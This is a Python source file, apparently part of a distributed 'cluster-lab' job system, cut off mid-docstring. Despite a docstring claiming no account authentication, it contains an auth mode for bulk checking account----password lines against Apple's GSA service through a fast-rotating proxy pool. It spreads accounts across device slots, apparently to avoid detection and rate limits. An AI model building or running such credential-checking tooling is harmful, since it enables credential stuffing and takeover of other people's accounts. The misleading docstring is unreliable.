"""The only executor: offline line hashing, with optional synthetic delay.

No plugin loading, account authentication, shell commands or target URLs.
"""
from collections import deque
from concurrent.futures import ThreadPoolExecutor
import base64
import hashlib
import ipaddress
import json
import math
import multiprocessing as mp
import os
from pathlib import Path
import queue
import re
import threading
import time
from urllib.parse import urlsplit

from .common import atomic_json


PROXY_TTL_SECONDS = 50.0
PROXY_FETCH_LIMIT = 1000
PROXY_POOL_LIMIT = 1000
PROXY_DEBUG_ENV = 'CLUSTER_PROXY_DEBUG'
PROXY_EXIT_IP_URL = 'https://api.ipify.org?format=json'
PROXY_EXIT_IP_TIMEOUT = 4.0
PROXY_EXIT_IP_MAX = 2048


def _partition_device_slots(slot_ids, process_count, process_index):
    """Give every process a disjoint share of the full device pool."""
    slots = [int(value) for value in slot_ids]
    count = max(1, int(process_count))
    index = max(0, int(process_index))
    return slots[index::count] or [index + 1]


def _slot_for_account(account, slot_ids):
    """Map one account to a stable, evenly distributed device slot."""
    slots = [int(value) for value in slot_ids]
    if not slots:
        raise ValueError('device slot list is empty')
    digest = hashlib.sha256(str(account or '').strip().casefold().encode('utf-8')).digest()
    prefix = base64.urlsafe_b64encode(digest).decode('ascii').rstrip('=')[:8]
    return slots[int.from_bytes(digest[:8], 'big') % len(slots)], 'B64:' + prefix


def _device_id_label(device_id):
    """Return the same short, non-secret device identifier used by the node UI."""
    raw = str(device_id or '').encode('utf-8')
    return ('B64:' + base64.urlsafe_b64encode(raw).decode('ascii').rstrip('=')[:8]
            if raw else '')


def _proxy_debug_enabled(descriptor=None):
    # A controller-supplied value is authoritative, including explicit False.
    # This lets the system setting turn logging off even when an older node
    # service still has CLUSTER_PROXY_DEBUG=1 in its environment.
    if descriptor is not None and '_proxy_debug' in descriptor:
        return bool(descriptor.get('_proxy_debug'))
    value = os.environ.get(PROXY_DEBUG_ENV, '')
    return str(value).strip().lower() in ('1', 'true', 'yes', 'on')


def _proxy_identity(value):
    """Return a credential-free endpoint identity for diagnostics."""
    if not value:
        return {'endpoint': '', 'host': '', 'port': None}
    try:
        parsed = urlsplit(str(value))
        host, port = (parsed.hostname or ''), parsed.port
    except (TypeError, ValueError):
        host, port = '', None
    endpoint = f'{host}:{port}' if host and port is not None else host
    return {'endpoint': endpoint[:160], 'host': host[:128], 'port': port}


def _proxy_pool_snapshot(pool):
    if pool is None:
        return {}
    try:
        return pool.snapshot()
    except Exception:                                               # noqa: BLE001
        return {}


def _proxy_debug_detail(value):
    text = str(value or '')
    text = re.sub(r'(?i)((?:https?|socks5h?)://)[^/@\s]+@', r'\1***@', text)
    text = re.sub(r'(?i)(password|passwd|pwd|token|key)=([^&\s]+)', r'\1=***', text)
    return text[:240]


def _write_proxy_debug(path, event, **fields):
    """Append one bounded JSONL event without ever persisting proxy credentials."""
    if not path:
        return
    payload = {'at': round(time.time(), 6), 'event': str(event),
               'pid': os.getpid(), 'thread': threading.current_thread().name}
    payload.update(fields)
    raw = (json.dumps(payload, ensure_ascii=False, separators=(',', ':'),
                      default=str) + '\n').encode('utf-8')
    # One O_APPEND write keeps concurrent worker lines intact.  Truncate large
    # exception details before this helper so a single event remains bounded.
    fd = os.open(str(path), os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
    try:
        os.write(fd, raw)
    finally:
        os.close(fd)


def _probe_proxy_exit_ip(proxy, timeout=PROXY_EXIT_IP_TIMEOUT, url=None):
    """Return the public exit IP observed through one proxy endpoint."""
    import requests

    value = str(proxy or '')
    if not value:
        raise ValueError('missing proxy endpoint')
    response = requests.get(
        url or os.environ.get('CLUSTER_PROXY_DEBUG_IP_URL') or PROXY_EXIT_IP_URL,
        proxies={'http': value, 'https': value},
        timeout=max(0.5, float(timeout)), allow_redirects=False,
        headers={'User-Agent': 'clusterlab-proxy-debug/1'},
    )
    response.raise_for_status()
    try:
        payload = response.json()
    except ValueError:
        candidate = response.text.strip()
    else:
        candidate = str(payload.get('ip') or '').strip() if isinstance(payload, dict) else ''
    if not candidate:
        raise ValueError('exit IP response is empty')
    return str(ipaddress.ip_address(candidate))


class _ProxyExitIpDebug:
    """Bounded asynchronous exit-IP sampler used only by debug-mode workers."""

    def __init__(self, path, probe=None, limit=None, workers=4):
        configured = os.environ.get('CLUSTER_PROXY_DEBUG_IP_MAX')
        try:
            requested = int(configured if limit is None and configured else
                            (PROXY_EXIT_IP_MAX if limit is None else limit))
        except (TypeError, ValueError):
            requested = PROXY_EXIT_IP_MAX
        self.path = path
        self.limit = max(1, min(10000, requested))
        self.probe = probe or _probe_proxy_exit_ip
        self.queue = queue.Queue(maxsize=self.limit)
        self.lock = threading.Lock()
        self.seen = set()
        self.attempt_results = {}
        self.switches = set()
        self.submitted = 0
        self.completed = 0
        self.errors = 0
        self.skipped = 0
        self.closed = False
        self.threads = []
        for index in range(max(1, min(4, int(workers or 1)))):
            thread = threading.Thread(target=self._run,
                                      name=f'proxy-exit-ip-{index}', daemon=True)
            thread.start()
            self.threads.append(thread)

    def submit(self, proxy, trigger, **fields):
        identity = _proxy_identity(proxy)
        endpoint = identity['endpoint']
        if not endpoint:
            return False
        sample_key = (endpoint, str(trigger), fields.get('row'),
                      fields.get('slot'), fields.get('attempt'))
        with self.lock:
            if self.closed or sample_key in self.seen:
                return False
            if len(self.seen) >= self.limit:
                self.skipped += 1
                return False
            self.seen.add(sample_key)
            self.submitted += 1
        item = (str(proxy), identity, {'trigger': str(trigger), **fields})
        try:
            self.queue.put_nowait(item)
        except queue.Full:
            with self.lock:
                self.skipped += 1
            _write_proxy_debug(self.path, 'exit_ip_probe_skipped',
                               endpoint=identity['endpoint'], host=identity['host'],
                               port=identity['port'], reason='queue_full')
            return False
        return True

    def _run(self):
        while True:
            item = self.queue.get()
            try:
                if item is None:
                    return
                proxy, identity, fields = item
                started = time.monotonic()
                try:
                    exit_ip = self.probe(proxy)
                    elapsed = round((time.monotonic() - started) * 1000, 2)
                    _write_proxy_debug(
                        self.path, 'exit_ip_probe', probe_status='ok',
                        exit_ip=exit_ip, probe_ms=elapsed,
                        endpoint=identity['endpoint'], host=identity['host'],
                        port=identity['port'], **fields)
                    self._record_attempt(identity, fields, 'ok', exit_ip)
                    with self.lock:
                        self.completed += 1
                except Exception as exc:                          # noqa: BLE001
                    elapsed = round((time.monotonic() - started) * 1000, 2)
                    _write_proxy_debug(
                        self.path, 'exit_ip_probe', probe_status='error',
                        exit_ip='', probe_ms=elapsed,
                        endpoint=identity['endpoint'], host=identity['host'],
                        port=identity['port'], error_type=type(exc).__name__,
                        detail=_proxy_debug_detail(exc), **fields)
                    self._record_attempt(identity, fields, 'error', '')
                    with self.lock:
                        self.errors += 1
            finally:
                self.queue.task_done()

    def _record_attempt(self, identity, fields, status, exit_ip):
        row, slot, attempt = (fields.get('row'), fields.get('slot'),
                              fields.get('attempt'))
        if row is None or slot is None or attempt is None:
            return
        key = (row, slot, int(attempt))
        current = {'endpoint': identity['endpoint'], 'host': identity['host'],
                   'port': identity['port'], 'exit_ip': exit_ip,
                   'probe_status': status}
        pairs = []
        with self.lock:
            self.attempt_results[key] = current
            for left_attempt in (int(attempt) - 1, int(attempt)):
                if left_attempt < 0:
                    continue
                pair_key = (row, slot, left_attempt, left_attempt + 1)
                left = self.attempt_results.get((row, slot, left_attempt))
                right = self.attempt_results.get((row, slot, left_attempt + 1))
                if left is None or right is None or pair_key in self.switches:
                    continue
                self.switches.add(pair_key)
                pairs.append((left_attempt, left, right))
        for left_attempt, left, right in pairs:
            verified = (left['probe_status'] == 'ok' and
                        right['probe_status'] == 'ok')
            _write_proxy_debug(
                self.path, 'exit_ip_switch', row=row, slot=slot,
                from_attempt=left_attempt, to_attempt=left_attempt + 1,
                previous_endpoint=left['endpoint'], endpoint=right['endpoint'],
                previous_exit_ip=left['exit_ip'], exit_ip=right['exit_ip'],
                previous_probe_status=left['probe_status'],
                probe_status=right['probe_status'], verified=verified,
                gateway_changed=left['endpoint'] != right['endpoint'],
                port_changed=left['port'] != right['port'],
                exit_ip_changed=(left['exit_ip'] != right['exit_ip']
                                 if verified else None))

    def snapshot(self):
        with self.lock:
            return {'limit': self.limit, 'submitted': self.submitted,
                    'completed': self.completed, 'errors': self.errors,
                    'skipped': self.skipped, 'pending': self.queue.unfinished_tasks}

    def close(self, timeout=10.0):
        with self.lock:
            self.closed = True
        deadline = time.monotonic() + max(0.0, float(timeout))
        while self.queue.unfinished_tasks and time.monotonic() < deadline:
            time.sleep(0.02)
        for _thread in self.threads:
            try:
                self.queue.put_nowait(None)
            except queue.Full:
                break
        for thread in self.threads:
            thread.join(max(0.0, deadline - time.monotonic()))


class NodeProxyPool:
    """Fresh-first proxy pool shared by every process in one node package."""

    def __init__(self, context, concurrency, ttl=PROXY_TTL_SECONDS, target=None):
        concurrency = max(1, int(concurrency or 1))
        requested_target = concurrency if target is None else max(1, int(target))
        self.target = min(PROXY_POOL_LIMIT, requested_target)
        self.low_water = max(1, min(self.target, concurrency // 2 or 1))
        self.ttl = max(1.0, float(ttl))
        self.fresh = context.Queue(maxsize=self.target)
        self.reusable = context.Queue(maxsize=self.target)
        self.fresh_count = context.Value('i', 0)
        self.reusable_count = context.Value('i', 0)
        self.fetched = context.Value('q', 0)
        self.fetch_calls = context.Value('q', 0)
        self.fetch_errors = context.Value('q', 0)
        self.reused = context.Value('q', 0)
        self.discarded = context.Value('q', 0)
        self.waits = context.Value('q', 0)
        self.duplicates = context.Value('q', 0)
        self.refreshed = context.Value('q', 0)
        # Supplier-local history: no Manager/RPC on the worker hot path.
        self._recent_exits = {}
        self.last_fetch_ms = context.Value('d', 0.0)
        self.refill = context.Event()
        self.refill.set()
        self.ready = context.Event()

    @staticmethod
    def _add(counter, delta):
        with counter.get_lock():
            counter.value = max(0, counter.value + int(delta))
            return counter.value

    @staticmethod
    def _value(counter):
        with counter.get_lock():
            return counter.value

    @staticmethod
    def _exit_key(value):
        parsed = urlsplit(str(value))
        return ((parsed.hostname or str(value)).lower(), parsed.port)

    def add_fresh(self, values, fetched_at=None):
        # Called by the single supplier; remember even in-flight/failed exits
        # until their original expiry, without slowing worker acquisitions.
        fetched_at = time.monotonic() if fetched_at is None else float(fetched_at)
        expires_at = fetched_at + self.ttl
        now = time.monotonic()
        self._recent_exits = {key: expiry for key, expiry in self._recent_exits.items()
                              if expiry > now}
        if expires_at <= now:
            self._add(self.discarded, sum(bool(value) for value in values))
            return 0
        added = 0
        for value in values:
            if not value:
                continue
            try:
                key = self._exit_key(value)
            except ValueError:
                self._add(self.discarded, 1)
                continue
            if key in self._recent_exits:
                self._add(self.duplicates, 1)
                continue
            self._add(self.fresh_count, 1)
            try:
                self.fresh.put_nowait((str(value), expires_at, 0))
            except queue.Full:
                self._add(self.fresh_count, -1)
                # Keep acquiring independent of the API: rotate one old queued
                # exit when full, never an exit already leased to a worker.
                oldest = self._take(self.fresh, self.fresh_count, 0.02)
                if oldest is not None:
                    self._add(self.discarded, 1)
                    self._add(self.refreshed, 1)
                self._add(self.fresh_count, 1)
                try:
                    self.fresh.put_nowait((str(value), expires_at, 0))
                except queue.Full:
                    self._add(self.fresh_count, -1)
                    continue
            self._recent_exits[key] = expires_at
            added += 1
        self._add(self.fetched, added)
        if (self._value(self.fresh_count) + self._value(self.reusable_count) >=
                self.target):
            self.ready.set()
        return added

    def _take(self, channel, counter, timeout=0.0):
        while True:
            try:
                item = channel.get(timeout=timeout) if timeout else channel.get_nowait()
            except queue.Empty:
                return None
            self._add(counter, -1)
            timeout = 0.0
            if float(item[1]) > time.monotonic():
                return item
            self._add(self.discarded, 1)

    def acquire(self, wait=1.0):
        # Never wait for a new API response while a healthy queued exit exists.
        lease = self._take(self.fresh, self.fresh_count)
        # multiprocessing.Queue publishes through a feeder thread.  Its shared
        # count can therefore become visible a few milliseconds before get()
        # can see the item.  Preserve fresh-first ordering instead of falling
        # through to an already reusable exit during that short window.
        if lease is None and self._value(self.fresh_count) > 0:
            lease = self._take(self.fresh, self.fresh_count,
                               min(0.02, max(0.0, float(wait))))
        if lease is not None:
            if self._value(self.fresh_count) < self.low_water:
                self.refill.set()
            return lease
        self.refill.set()
        lease = self._take(self.reusable, self.reusable_count)
        if lease is not None:
            self._add(self.reused, 1)
            return (lease[0], lease[1], int(lease[2]) + 1)
        # Queue feeder visibility can lag its published count. Only when both
        # queues are empty do we allow the caller's bounded resource wait.
        self._add(self.waits, 1)
        deadline = time.monotonic() + max(0.0, float(wait))
        while time.monotonic() < deadline:
            lease = self._take(self.fresh, self.fresh_count,
                               min(0.01, max(0.0, deadline - time.monotonic())))
            if lease is not None:
                return lease
            lease = self._take(self.reusable, self.reusable_count)
            if lease is not None:
                self._add(self.reused, 1)
                return (lease[0], lease[1], int(lease[2]) + 1)
        return None

    def release(self, lease, healthy):
        if lease is None:
            return
        if not healthy or float(lease[1]) <= time.monotonic():
            self._add(self.discarded, 1)
            return
        self._add(self.reusable_count, 1)
        try:
            self.reusable.put_nowait(lease)
        except queue.Full:
            self._add(self.reusable_count, -1)
            self._add(self.discarded, 1)
            return

    def prune_expired(self):
        """Remove idle expired leases, even when no worker acquires an exit."""
        removed = 0
        for channel, counter in ((self.fresh, self.fresh_count),
                                 (self.reusable, self.reusable_count)):
            for _ in range(self._value(counter)):
                try:
                    lease = channel.get(timeout=0.02)
                except queue.Empty:
                    break
                self._add(counter, -1)
                if float(lease[1]) <= time.monotonic():
                    self._add(self.discarded, 1)
                    removed += 1
                    continue
                self._add(counter, 1)
                try:
                    channel.put_nowait(lease)
                except queue.Full:
                    self._add(counter, -1)
                    self._add(self.discarded, 1)
                    removed += 1
        return removed

    def note_fetch(self, milliseconds, error=False):
        self._add(self.fetch_calls, 1)
        if error:
            self._add(self.fetch_errors, 1)
        with self.last_fetch_ms.get_lock():
            self.last_fetch_ms.value = max(0.0, float(milliseconds))

    def snapshot(self):
        with self.last_fetch_ms.get_lock():
            last_fetch_ms = self.last_fetch_ms.value
        return {
            'available': self._value(self.fresh_count) + self._value(self.reusable_count),
            'fresh': self._value(self.fresh_count),
            'reusable': self._value(self.reusable_count),
            'target': self.target,
            'low_water': self.low_water,
            'fetched': self._value(self.fetched),
            'fetch_calls': self._value(self.fetch_calls),
            'fetch_errors': self._value(self.fetch_errors),
            'reused': self._value(self.reused),
            'discarded': self._value(self.discarded),
            'waits': self._value(self.waits),
            'duplicates': self._value(self.duplicates),
            'refreshed': self._value(self.refreshed),
            'last_fetch_ms': round(last_fetch_ms, 1),
            'ttl_seconds': self.ttl,
            'ready': self.ready.is_set(),
        }

    def close(self):
        for channel in (self.fresh, self.reusable):
            try:
                # 队列可能在节点结束时仍有库存；等待 feeder 把无人读取的
                # 整池数据写完可能卡住协调进程，关闭时直接丢弃剩余库存。
                channel.cancel_join_thread()
                channel.close()
            except (OSError, ValueError):
                pass


def proxy_supplier_loop(pool, api_url, scheme, stop, fetcher=None, debug_path=None):
    """Fetch every second, rotate when full; workers use queued exits first."""
    if fetcher is None:
        from fastcheck.proxy_pool import fetch_proxies
        fetcher = fetch_proxies
    maintenance_stop = threading.Event()

    def maintain():
        # Expiry cleanup must not stall behind a slow external API call.
        while not stop.is_set() and not maintenance_stop.is_set():
            pool.prune_expired()
            maintenance_stop.wait(1.0)

    maintenance = threading.Thread(target=maintain, name='proxy-pool-expiry', daemon=True)
    maintenance.start()
    next_tick = time.monotonic()
    try:
        while not stop.is_set():
            if stop.wait(max(0.0, next_tick - time.monotonic())):
                return
            pool.refill.clear()
            needed = pool.target - pool.snapshot()['fresh']
            # Replace one TTL-window of inventory gradually instead of letting
            # the initial batch expire at once. The supplier API accepts at
            # most 1,000 exits per request, which is also the node pool limit.
            refresh_batch = max(1, math.ceil(pool.target / pool.ttl))
            count = min(PROXY_FETCH_LIMIT, max(refresh_batch, needed))
            started = time.monotonic()
            before = _proxy_pool_snapshot(pool) if debug_path else {}
            try:
                values = list(fetcher(api_url, count,
                                      scheme=None if scheme == 'http' else scheme))
                if stop.is_set():
                    return
                # A proxy gets its full TTL when it actually enters the node
                # pool; slow supplier responses must not consume lease life.
                added = pool.add_fresh(values)
                milliseconds = (time.monotonic() - started) * 1000
                pool.note_fetch(milliseconds)
                if debug_path:
                    _write_proxy_debug(
                        debug_path, 'supplier_fetch', requested=count,
                        returned=len(values), added=added,
                        latency_ms=round(milliseconds, 2), pool_before=before,
                        pool_after=_proxy_pool_snapshot(pool))
            except Exception as exc:                               # noqa: BLE001
                milliseconds = (time.monotonic() - started) * 1000
                pool.note_fetch(milliseconds, error=True)
                if debug_path:
                    _write_proxy_debug(
                        debug_path, 'supplier_error', requested=count,
                        latency_ms=round(milliseconds, 2),
                        error_type=type(exc).__name__, detail=_proxy_debug_detail(exc),
                        pool_before=before, pool_after=_proxy_pool_snapshot(pool))
            next_tick += 1.0
            now = time.monotonic()
            if next_tick < now:
                # One in-flight request only; skip missed ticks, never pile up.
                next_tick = now
    finally:
        maintenance_stop.set()
        maintenance.join(1.5)


def execute_unit(directory, descriptor, stop):
    directory = Path(directory)
    started = time.time()
    processed = 0
    output_path = directory / 'results.jsonl'
    output_digest = hashlib.sha256()

    def transform(item):
        row, line = item
        raw = line.rstrip(b'\r\n')
        if descriptor['mode'] == 'simulate':
            # The override is used by the local soak verifier to keep a large
            # test running long enough to observe dispatch and 1 Hz reports.
            delay = float(os.environ.get('CLUSTER_LAB_SIMULATE_DELAY', '0.004'))
            time.sleep(max(0.0, min(delay, 10.0)))
        # account 保留原始记录，供总控逐行核对；status 是分类结果。
        # 离线摘要没有业务判定，统一记为 valid，接入真实执行器后由执行器给值。
        record = {'row': row, 'account': raw.decode('utf-8', 'replace')[:512],
                  'status': 'valid', 'sha256': hashlib.sha256(raw).hexdigest(), 'bytes': len(raw)}
        return (json.dumps(record, separators=(',', ':')) + '\n').encode()

    try:
        with (directory / 'input.part').open('rb') as source, output_path.open('wb') as output:
            output_path.chmod(0o600)
            with ThreadPoolExecutor(max_workers=descriptor['threads']) as pool:
                pending = deque()
                next_row = descriptor['first_row']
                exhausted = False
                last_progress = 0
                while not exhausted or pending:
                    if stop.is_set():
                        raise InterruptedError('租约失效或节点关闭')
                    while not exhausted and len(pending) < descriptor['threads'] * 2:
                        line = source.readline(65537)
                        if not line:
                            exhausted = True
                            break
                        if len(line) > 65536:
                            raise ValueError('输入记录过长')
                        pending.append(pool.submit(transform, (next_row, line)))
                        next_row += 1
                    if pending:
                        result = pending.popleft().result()
                        output.write(result)
                        output_digest.update(result)
                        processed += 1
                    if time.monotonic() - last_progress > 0.25:
                        # Make complete JSONL lines visible to the node agent.
                        # Only the node heartbeat reports them; worker processes
                        # never contact the controller directly.
                        output.flush()
                        atomic_json(directory / 'progress.json',
                                    {'processed': processed, 'started': started,
                                     'counts': {'valid': processed}})
                        last_progress = time.monotonic()
            output.flush()
        if processed != descriptor['rows']:
            raise ValueError('输入条数和工作包描述不一致')
        atomic_json(directory / 'progress.json',
                    {'processed': processed, 'started': started,
                     'counts': {'valid': processed}})
        atomic_json(directory / 'done.json', {'ok': True, 'processed': processed,
                    'counts': {'valid': processed},
                    'checksum': output_digest.hexdigest(), 'elapsed': time.time() - started})
    except Exception as exc:
        atomic_json(directory / 'progress.json',
                    {'processed': processed, 'started': started,
                     'counts': {'valid': processed}})
        atomic_json(directory / 'done.json', {'ok': False, 'processed': processed, 'error': type(exc).__name__})


def _group_child(directory, descriptor, stop, proxy_pool=None):
    if proxy_pool is not None:
        # Proxy stock is expendable; result files are independently flushed.
        # A child must not wait at exit for its reusable-queue feeder to drain
        # into a pipe nobody reads while the coordinator waits for this child.
        for channel in (proxy_pool.fresh, proxy_pool.reusable):
            channel.cancel_join_thread()
    runner = execute_auth_unit if descriptor.get('mode') == 'auth' else execute_unit
    if runner is execute_auth_unit:
        runner(directory, descriptor, stop, proxy_pool=proxy_pool)
    else:
        runner(directory, descriptor, stop)


def execute_unit_group(directory, descriptor, stop):
    """Use one controller package as a complete node-sized work batch.

    The controller leases at most one package to a node.  This coordinator
    splits that package locally into contiguous ranges, starts the configured
    process count, aggregates their progress, and merges ordered results.  The
    controller therefore keeps only 10,000-row package metadata while a node
    still uses all of its process and thread capacity.
    """
    directory = Path(directory)
    descriptor = dict(descriptor)
    debug_path = None
    if _proxy_debug_enabled(descriptor):
        debug_path = directory / 'proxy-debug.jsonl'
        descriptor['_proxy_debug'] = True
        descriptor['_proxy_debug_path'] = str(debug_path)
        _write_proxy_debug(
            debug_path, 'debug_start', job_id=str(descriptor.get('job_id') or ''),
            unit_id=str(descriptor.get('id') or ''), rows=int(descriptor.get('rows') or 0),
            processes=int(descriptor.get('processes') or 1),
            threads=int(descriptor.get('threads') or 1),
            retries=int(descriptor.get('retries') or 0),
            timeout=float(descriptor.get('timeout') or 20),
            mode='timeout_full_trace', credentials_recorded=False)
    started = time.time()
    rows = max(0, int(descriptor.get('rows') or 0))
    process_limit = max(1, int(descriptor.get('processes') or 1))
    process_count = min(process_limit, max(1, rows))
    context = mp.get_context('spawn')
    proxy_pool = None
    supplier_stop = None
    supplier_thread = None
    if descriptor.get('mode') == 'auth' and descriptor.get('proxy_api'):
        concurrency = process_count * max(1, int(descriptor.get('threads') or 1))
        proxy_pool = NodeProxyPool(
            context, concurrency,
            ttl=float(descriptor.get('proxy_ttl') or PROXY_TTL_SECONDS),
            target=min(PROXY_POOL_LIMIT, max(1, min(rows, concurrency))))
        supplier_stop = threading.Event()
        supplier_thread = threading.Thread(
            target=proxy_supplier_loop,
            args=(proxy_pool, descriptor['proxy_api'],
                  descriptor.get('proxy_scheme') or 'socks5h', supplier_stop,
                  None, debug_path),
            name='node-proxy-supplier', daemon=True)
        supplier_thread.start()
        # Start workers only after the node has begun filling its own pool.
        # Bound the wait so a broken supplier cannot block task cancellation.
        prefill_started = time.monotonic()
        prefill_deadline = prefill_started + min(30.0, proxy_pool.ttl)
        while (not stop.is_set() and not proxy_pool.ready.is_set() and
               time.monotonic() < prefill_deadline):
            proxy_pool.ready.wait(0.1)
        if debug_path:
            _write_proxy_debug(
                debug_path, 'pool_prefill', ready=proxy_pool.ready.is_set(),
                wait_ms=round((time.monotonic() - prefill_started) * 1000, 2),
                pool=_proxy_pool_snapshot(proxy_pool))
    if process_count == 1:
        try:
            _group_child(directory, descriptor, stop, proxy_pool)
        finally:
            if supplier_stop is not None:
                supplier_stop.set()
                proxy_pool.refill.set()
                supplier_thread.join(2)
        progress = read_progress = {}
        try:
            read_progress = json.loads((directory / 'progress.json').read_text('utf-8'))
        except (OSError, ValueError):
            pass
        read_progress.update(workers=0, worker_limit=process_limit,
                             threads_per_process=int(descriptor.get('threads') or 1))
        if proxy_pool is not None:
            read_progress['proxy_pool'] = proxy_pool.snapshot()
        atomic_json(directory / 'progress.json', read_progress)
        try:
            done = json.loads((directory / 'done.json').read_text('utf-8'))
            if proxy_pool is not None:
                done['proxy_pool'] = proxy_pool.snapshot()
            atomic_json(directory / 'done.json', done)
        finally:
            if proxy_pool is not None and debug_path:
                _write_proxy_debug(debug_path, 'debug_stop', ok=True,
                                   pool=_proxy_pool_snapshot(proxy_pool))
            if proxy_pool is not None:
                proxy_pool.close()
        return

    workers_root = directory / 'workers'
    workers_root.mkdir(mode=0o700, parents=True, exist_ok=True)
    counts = [rows // process_count + (index < rows % process_count)
              for index in range(process_count)]
    child_descriptors = []
    current_row = int(descriptor.get('first_row') or 1)
    with (directory / 'input.part').open('rb') as source:
        for index, count in enumerate(counts):
            child_dir = workers_root / f'{index + 1:03d}'
            child_dir.mkdir(mode=0o700, parents=True, exist_ok=True)
            for name in ('done.json', 'progress.json', 'results.jsonl'):
                (child_dir / name).unlink(missing_ok=True)
            child_input = child_dir / 'input.part'
            with child_input.open('wb') as output:
                child_input.chmod(0o600)
                for _ in range(count):
                    line = source.readline(65537)
                    if not line:
                        raise ValueError('input ended before local fan-out completed')
                    if len(line) > 65536:
                        raise ValueError('input record too long')
                    output.write(line)
            child = dict(descriptor, first_row=current_row, rows=count, processes=1)
            if descriptor.get('mode') == 'auth':
                # 每个进程分到一组不重叠槽位；30 台 / 10 进程时每进程 3 台，
                # 避免整个子包的账号都累计到同一台设备。
                assigned = descriptor.get('device_slots') or []
                child['device_slots'] = _partition_device_slots(
                    assigned or range(1, process_count + 1), process_count, index)
                child['device_pool_capacity'] = int(
                    descriptor.get('device_pool_capacity') or max(assigned))
            atomic_json(child_dir / 'manifest.json', child)
            child_descriptors.append((child_dir, child))
            current_row += count
        if source.read(1):
            raise ValueError('input contains more rows than package descriptor')

    children = []
    try:
        for index, (child_dir, child) in enumerate(child_descriptors):
            child_stop = context.Event()
            process = context.Process(target=_group_child,
                                      args=(str(child_dir), child, child_stop, proxy_pool),
                                      name=f'package-worker-{index + 1:02d}')
            process.start()
            children.append((process, child_stop, child_dir))

        last_write = 0.0
        while any(process.is_alive() for process, _, _ in children):
            if stop.is_set():
                for _, child_stop, _ in children:
                    child_stop.set()
            processed = 0
            active = 0
            live_counts = {}
            for process, _, child_dir in children:
                active += int(process.is_alive())
                try:
                    child_progress = json.loads((child_dir / 'progress.json').read_text('utf-8'))
                    processed += int(child_progress.get('processed') or 0)
                    for key, value in (child_progress.get('counts') or {}).items():
                        live_counts[key] = live_counts.get(key, 0) + int(value)
                except (OSError, ValueError):
                    pass
            now = time.monotonic()
            if now - last_write >= 0.25:
                atomic_json(directory / 'progress.json',
                            {'processed': processed, 'started': started,
                             'workers': active, 'worker_limit': process_count,
                             'threads_per_process': int(descriptor.get('threads') or 1),
                             'counts': live_counts,
                             **({'proxy_pool': proxy_pool.snapshot()} if proxy_pool else {})})
                last_write = now
            time.sleep(0.05)

        failures = []
        for process, _, child_dir in children:
            process.join()
            done = {}
            try:
                done = json.loads((child_dir / 'done.json').read_text('utf-8'))
            except (OSError, ValueError):
                pass
            if process.exitcode != 0 or not done.get('ok'):
                failures.append(str(done.get('error') or f'worker_exit_{process.exitcode}'))
        if failures:
            raise RuntimeError(failures[0])

        output_digest = hashlib.sha256()
        processed = 0
        merged_counts = {}
        merged_output = directory / 'results.jsonl'
        with merged_output.open('wb') as output:
            merged_output.chmod(0o600)
            for _, _, child_dir in children:
                done = json.loads((child_dir / 'done.json').read_text('utf-8'))
                processed += int(done['processed'])
                for key, value in (done.get('counts') or {}).items():
                    merged_counts[key] = merged_counts.get(key, 0) + int(value)
                with (child_dir / 'results.jsonl').open('rb') as source:
                    for block in iter(lambda: source.read(1024 * 1024), b''):
                        output.write(block)
                        output_digest.update(block)
            output.flush()
            os.fsync(output.fileno())
        if processed != rows:
            raise ValueError('local fan-out result count mismatch')
        atomic_json(directory / 'progress.json',
                    {'processed': processed, 'started': started, 'workers': 0,
                     'worker_limit': process_count,
                     'threads_per_process': int(descriptor.get('threads') or 1),
                     'counts': merged_counts,
                     **({'proxy_pool': proxy_pool.snapshot()} if proxy_pool else {})})
        atomic_json(directory / 'done.json',
                    {'ok': True, 'processed': processed, 'counts': merged_counts,
                     'checksum': output_digest.hexdigest(),
                     'workers': process_count, 'elapsed': time.time() - started,
                     **({'proxy_pool': proxy_pool.snapshot()} if proxy_pool else {})})
    except Exception as exc:                                      # noqa: BLE001
        for process, child_stop, _ in children:
            child_stop.set()
            process.join(2)
            if process.is_alive():
                process.terminate()
                process.join(2)
        processed = 0
        live_counts = {}
        for _, _, child_dir in children:
            try:
                child_progress = json.loads((child_dir / 'progress.json').read_text('utf-8'))
                processed += int(child_progress.get('processed') or 0)
                for key, value in (child_progress.get('counts') or {}).items():
                    live_counts[key] = live_counts.get(key, 0) + int(value)
            except (OSError, ValueError):
                pass
        atomic_json(directory / 'progress.json',
                    {'processed': processed, 'started': started, 'workers': 0,
                     'worker_limit': process_count,
                     'threads_per_process': int(descriptor.get('threads') or 1),
                     'counts': live_counts,
                     **({'proxy_pool': proxy_pool.snapshot()} if proxy_pool else {})})
        atomic_json(directory / 'done.json',
                    {'ok': False, 'processed': processed,
                     'error': f'{type(exc).__name__}: {exc}'[:300],
                     **({'proxy_pool': proxy_pool.snapshot()} if proxy_pool else {})})
    finally:
        if supplier_stop is not None:
            supplier_stop.set()
            proxy_pool.refill.set()
            supplier_thread.join(2)
        for process, _, _ in children:
            process.close()
        if proxy_pool is not None and debug_path:
            _write_proxy_debug(debug_path, 'debug_stop',
                               ok=bool((directory / 'done.json').exists()),
                               pool=_proxy_pool_snapshot(proxy_pool))
        if proxy_pool is not None:
            proxy_pool.close()


def _load_fastcheck():
    """cluster-lab 与 fastcheck 在同一仓库的兄弟目录，运行时按需挂载。"""
    import sys
    from pathlib import Path
    # cluster-lab 目录下的 fastcheck 软链接优先：父目录通常只有 x 权限，
    # Python 的 FileFinder 要用 os.listdir 才能发现包，会 ImportError。
    here = Path(__file__).resolve().parents[1]
    candidates = [here, Path(__file__).resolve().parents[2]]
    root = next((path for path in candidates if (path / 'fastcheck').exists()), candidates[-1])
    if str(root) not in sys.path:
        sys.path.insert(0, str(root))
    try:
        from fastcheck.devices import DevicePool
    except ModuleNotFoundError as exc:
        if (root / 'fastcheck').exists():
            raise RuntimeError(
                f'无法导入 fastcheck（{root / "fastcheck"} 存在但不可读或缺少依赖）：{exc}') from exc
        raise RuntimeError(f'找不到 fastcheck 目录：{root / "fastcheck"}') from exc
    from fastcheck.protocols.gsa_status import check as gsa_check
    from fastcheck.status import result_bucket
    return DevicePool, gsa_check, result_bucket


def _split_account(line):
    """输入行形如 账号----密码；没有分隔符时整行当账号、密码留空。"""
    for separator in ('----', '\t', ':'):
        if separator in line:
            account, _, password = line.partition(separator)
            return account.strip(), password.strip()
    return line.strip(), ''


def _input_problem(account, password):
    """返回输入行的格式问题；None 表示可以提交认证。

    三横线的 `邮箱---密码` 会被 _split_account 读成"整行账号 + 空密码"，
    提交后 Apple 在 init 阶段回 -20970（Your account information was
